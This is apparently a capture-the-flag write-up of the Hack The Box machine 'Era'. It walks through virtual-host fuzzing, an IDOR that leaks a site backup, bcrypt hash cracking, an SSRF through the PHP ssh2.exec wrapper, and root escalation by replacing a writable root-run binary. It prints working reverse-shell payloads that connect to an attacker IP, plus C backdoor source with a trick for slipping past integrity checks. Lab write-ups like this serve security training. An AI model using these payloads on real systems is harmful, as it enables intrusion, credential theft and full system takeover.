# Era

> Imported from `/mnt/hgfs/CTF/HTB/Era.pdf`
> Category: `web`

Era




Era
https://app.hackthebox.com/machines/Era




IP


  10.10.11.79


Host


  era.htb




Nmap Result




Web Enumeartion
We Check the Website http://era.htb but we found nothing usefull there




     We perform Fuzzing for Virtual Hosts using wfuzz and Host Header Manipulation


  wfuzz -c -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-
  110000.txt -u "http://era.htb/" -H "Host: FUZZ.era.htb" --hw 10


     We Found the Parameter file




     We add a new entry to /etc/hosts to resolve file.era.htb locally


  echo "10.10.11.79 file.era.htb" | sudo tee -a /etc/hosts


     Whe open http://file.era.htb in Browser


        Http://file.era.htb/

     _We discovered several functions, including a login feature, but we don't have valid
     credentials yet
     Next, we check whether a registration function is available




     We perform forced browsing with feroxbuster to discover hidden files and directories on
     file.era.htb


  feroxbuster -u http://file.era.htb/ -w /usr/share/seclists/Discovery/Web-
  Content/raft-medium-directories.txt -x php,html,js,json,txt,log -t 50 -e


     We found a register page




We open that Page http://file.era.htb/register.php and register a new User




Login with the User




At http://file.era.htb/upload.php we have a Upload Function




We upload some random File

Every Upload have a new id like http://file.era.htb/download.php?id=1879




     We generate a numeric wordlist with seq and save it as id.txt


  seq 0 100 > id.txt


     We fuzz the id parameter using ffuf to discover valid download endpoints
     Insert you valid cookie from your logged in User (F12 devtools - Storage)


  ffuf -u http://file.era.htb/download.php?id=FUZZ -w id.txt -mc 200 -H "Cookie:
  PHPSESSID=o5egfo558e7nbmu2lgqrqp53cv"


      Every ID have [Status: 200, Size: 7686, Words: 3161, Lines: 267, ] (FILE NOT FOUND)
     ID Number 54 have a different Size and Words Count
     [Status: 200, Size: 6378, Words: 2552, Lines: 222, Duration: 47ms]




     We open http://file.era.htb/download.php?id=54 and download site-backup-30-08-24.zip




Datbase Dump
     **We open the SQLite database using sqlite3


  sqlite3 filedb.sqlite


     We enumerate tables and extract credentials from the users table


  .tables

  SELECT user_name, user_password FROM users;




     Put the Hashes in a File and remove all before $2y.....


  admin_ef01cab31aa|$2y$10$wDbohsUaezf74d3sMNRPi.o93wDxJqphM2m0VVUp41If6WrYr.QPC
  $2y$10$S9EOSDqF1RzNUvyVj7OtJ.mskgP1spN3g2dneU.D.ABQLhSV2Qvxm
  $2y$10$xQmS7JL8UT4B3jAYK7jsNeZ4I.YqaFFnZNA/2GCxLveQ805kuQGOK
  $2b$12$HkRKUdjjOdf2WuTXovkHIOXwVDfSrgCqqHPpE37uWejRqUWqwEL2.
  $2a$10$iccCEz6.5.W2p7CSBOr3ReaOqyNmINMH1LaqeQaL22a1T1V/IddE6
  $2a$10$PkV/LAd07ftxVzBHhrpgcOwD3G1omX4Dk2Y56Tv9DpuUV/dh/a1wC


     We crack the extracted password hashes using hashcat with mode 3200 and the
     rockyou.txt wordlist


  hashcat -m 3200 hashes.txt /usr/share/wordlists/rockyou.txt


User eric PW= america
User yuri PW= mustang




Update Security Questions
     We open http://file.era.htb/login.php and Login wie the found creds of yuri (PW=
     mustang)
     We Update the Security Questions with the founded admin User admin_ef01cab31aa
     inside the SQL Database
     http://file.era.htb/reset.php




We Login with Security Question http://file.era.htb/security_login.php




Successfully Login as admin User




SSRF Exploitation through IDOR and Malicious Stream
Wrapper Injection
     At the site-backup-30-08-24.zip File we was Download before we analyze the
     download.php File


        Download.php

     The file contains a Server-Side Request Forgery (SSRF) vulnerability due to improper use of
     user input with PHP stream wrappers inside the fopen() function.

        The script allows users (specifically admins via $_SESSION['erauser'] === 1 ) to preview
        files instead of downloading them by passing ?show=true and a format= parameter.
        The format parameter is directly concatenated with the file path, e.g.: $file_content =
         fopen($wrapper ? $wrapper . $file : $file, 'r');
        If format contains something like ssh2.exec://127.0.0.1 , the resulting string might look
        li ssh2.exec://127.0.0.1/secret_file.txt
        PHP will interpret this as a stream wrapper, allowing access to remote services like SSH,
        FTP, HTTP, etc., from the server itself.
        Since the format input is not sanitized or restricted to safe values, attackers can abuse this
        to:


           - Trigger SSRF to internal services (e.g. `http://127.0.0.1:8000/admin`)

           - Run commands using `ssh2.exec://`

           - Read `php://filter`, `data://`, or `file://` resources (LFI/RFI variants)
           -




        Info

     Testing PHP Wrappers
     Building on the discovery of the format= parameter, I tested various PHP stream wrappers to
     assess how the server handled them. I found that the input was directly interpreted, allowing me
     to specify the ssh2.exec:// wrapper. By pointing it to 127.0.0.1 , I was able to initiate
     command execution over SSH on the local machine.

     Earlier in the assessment, I had recovered valid SSH credentials from a database dump:

        Username: eric
        Password: america

     Using these credentials, I successfully authenticated via the ssh2 wrapper and executed
     commands on the server.



Revshell
     We Upload a Random File at http://file.era.htb/upload.php
     We need the ID Number in our Payload




     Open a listener (i like pwncat 😎 )


  pwncat-cs -p 4444


     Open the Payload in the Browser


  http://file.era.htb/download.php?
  id=4817&show=true&format=ssh2.exec://eric:america@127.0.0.1/bash%20-c%20%27bash%20-
  i%20%3E%26%20%2Fdev%2Ftcp%2F10.10.xx.xx%2F4444%200%3E%261;true%27


     We got a connection back




        Note

     🔍 **Payload Explanation
     The URL targets the vulnerable download.php endpoint, abusing the format= parameter to
     inject a PHP stream wrapper ( ssh2.exec:// ). This wrapper is used to execute a command
     over SSH on 127.0.0.1 using the credentials eric:america .

     The command executed is:

     bash -c 'bash -i >& /dev/tcp/10.10.xx.xx/4444 0>&1;true'

     This spawns an interactive reverse shell from the server back to the attacker’s machine on
     port 4444 .




     💥 What it does:
        Authenticates via SSH to localhost with eric:america
        Runs bash in interactive mode ( -i )
        Redirects stdin, stdout, and stderr to the attacker's IP/port
        Attacker gets a remote shell if listener is active ( nc -lvnp 4444 )


       http://file.era.htb/download.php?
       id=4817&show=true&format=ssh2.exec://eric:america@127.0.0.1/bash%20-
       c%20%27bash%20-
       i%20%3E%26%20%2Fdev%2Ftcp%2F10.10.xx.xx%2F4444%200%3E%261;true%27




User Flagg 🏁
     We read the user flag from /home/eric/user.txt


  cat /home/eric/user.txt




Privesc via Writable Root-Owned Binary
     We run the id command to verify the current user context and group memberships


  id


     eric is in the devs Group




     We host linpeas.sh


  python3 -m http.server


     We download the linpeas.sh and run it


  wget http//10.10.1x.xx/linpeas.sh -O linpeas.sh && chmod +x linpeas.sh &&
  ./linpeas.sh


     The binary located at /opt/AV/periodic-checks/ is owned by root , but since we're part
     of the devs group, we have write permissions on it




     We navigate to the /opt/AV/periodic-checks/ directory and list all files with detailed
     permissions


  cd /opt/AV/periodic-checks/ && ls -al




     We create a C-based reverse shell payload and save it as backdoor.c


  printf '#include <stdlib.h>\nint main() {\n     system("/bin/bash -c '\''bash -i >&
  /dev/tcp/10.10.xx.xx/4444 0>&1'\''");\n     return 0;\n}\n' > backdoor.c


     We compile the reverse shell payload as a statically linked ELF binary named
     monitor_backdoor


  gcc -static -o monitor_backdoor backdoor.c


     We inspect the section headers of the monitor ELF binary using readelf -S


  readelf -S /opt/AV/periodic-checks/monitor




     We extract the .text_sig section from the original monitor binary using objcopy


  objcopy --dump-section .text_sig=sig /opt/AV/periodic-checks/monitor


     We append the extracted .text_sig section to the monitor_backdoor binary using
     objcopy


  objcopy --add-section .text_sig=sig monitor_backdoor


     We open a listener


  pwncat-cs -p 4444


     We replace the original monitor binary with our backdoored version


  cp monitor_backdoor /opt/AV/periodic-checks/monitor


     After few Seconds we got a revshell back with root rights




Root Flagg
     We read the root flag from /root/root.txt


  cat /root/root.txt




Explanation
        Note

     🔍 What Is /opt/AV/periodic-checks/monitor ?
     The file /opt/AV/periodic-checks/monitor appears to be part of a custom or third-party
     antivirus or system monitoring solution installed on the machine. Based on its location
     ( /opt/AV/periodic-checks/ ), it’s likely intended to run periodically — either through a cronjob,
     systemd timer, or another scheduler — to perform automated security or health checks on the
     system.

     Such binaries typically run as root , as they may need access to sensitive system areas or
     logs. That makes them high-value targets for privilege escalation.



        Note

     🛠️Exploiting Group Write Access and Injecting a Custom
     Shellcode Binary
     While enumerating the system, I discovered that the binary located at /opt/AV/periodic-
      checks/monitor was owned by root , but had group write permissions. Additionally, my
     user was a member of the devs group, which had write access to that file. This
     misconfiguration allowed me to overwrite a root-owned executable, opening the door for
     privilege escalation.

     To take advantage of this, I use a small C program that opens a reverse shell back to my
     attacker machine using bash . The code looks like this:

     #include <stdlib.h> int main() { system("/bin/bash -c 'bash -i >&
     /dev/tcp/10.10.xx.xx/4444 0>&1'"); return 0; }

     I compiled it statically to avoid dependency issues:

     gcc -static -o monitor_backdoor backdoor.c

     Before replacing the original binary, I extracted the existing .text_sig section using objcopy :

     objcopy --dump-section .text_sig=sig /opt/AV/periodic-checks/monitor

     Then I injected that same .text_sig section into my custom backdoor binary. This step helps
     preserve the structure and layout expected by any process or service that interacts with that
     binary — possibly to bypass integrity checks or format validation:

     objcopy --add-section .text_sig=sig monitor_backdoor

     Finally, I replaced the original binary with my backdoored version:



     Why .text_sig ?
     The .text_sig section is sometimes used by security agents or monitoring frameworks as a
     signature or marker for integrity verification, format validation, or anti-tamper checks. By
     copying and reusing this section from the original binary, I ensured:

        The binary structure and layout remained similar to the original.
        Any security mechanisms that check for the presence of .text_sig wouldn’t immediately
        flag it as malicious.
        It could potentially bypass basic integrity checks or naive whitelisting systems that depend
        on section-level validation.

     This step was a precaution to increase the stealth and compatibility of the replacement binary
     — mimicking the original as closely as possible.

     cp monitor_backdoor /opt/AV/periodic-checks/monitor

     Since the binary is likely executed periodically by a privileged user (e.g., via cron or a monitoring
     daemon), the next time it's run, it will trigger the reverse shell and connect back to my listener:

     pwncat-cs -p 4444

     This technique worked because of three critical issues:

        The file was owned by root but writable by the devs group
        My user was a member of devs
        There were no execution restrictions or binary integrity validation in place

     By combining a custom C payload, static compilation, and section injection, I was able to
     stealthily gain code execution as root.




                                                     1/1
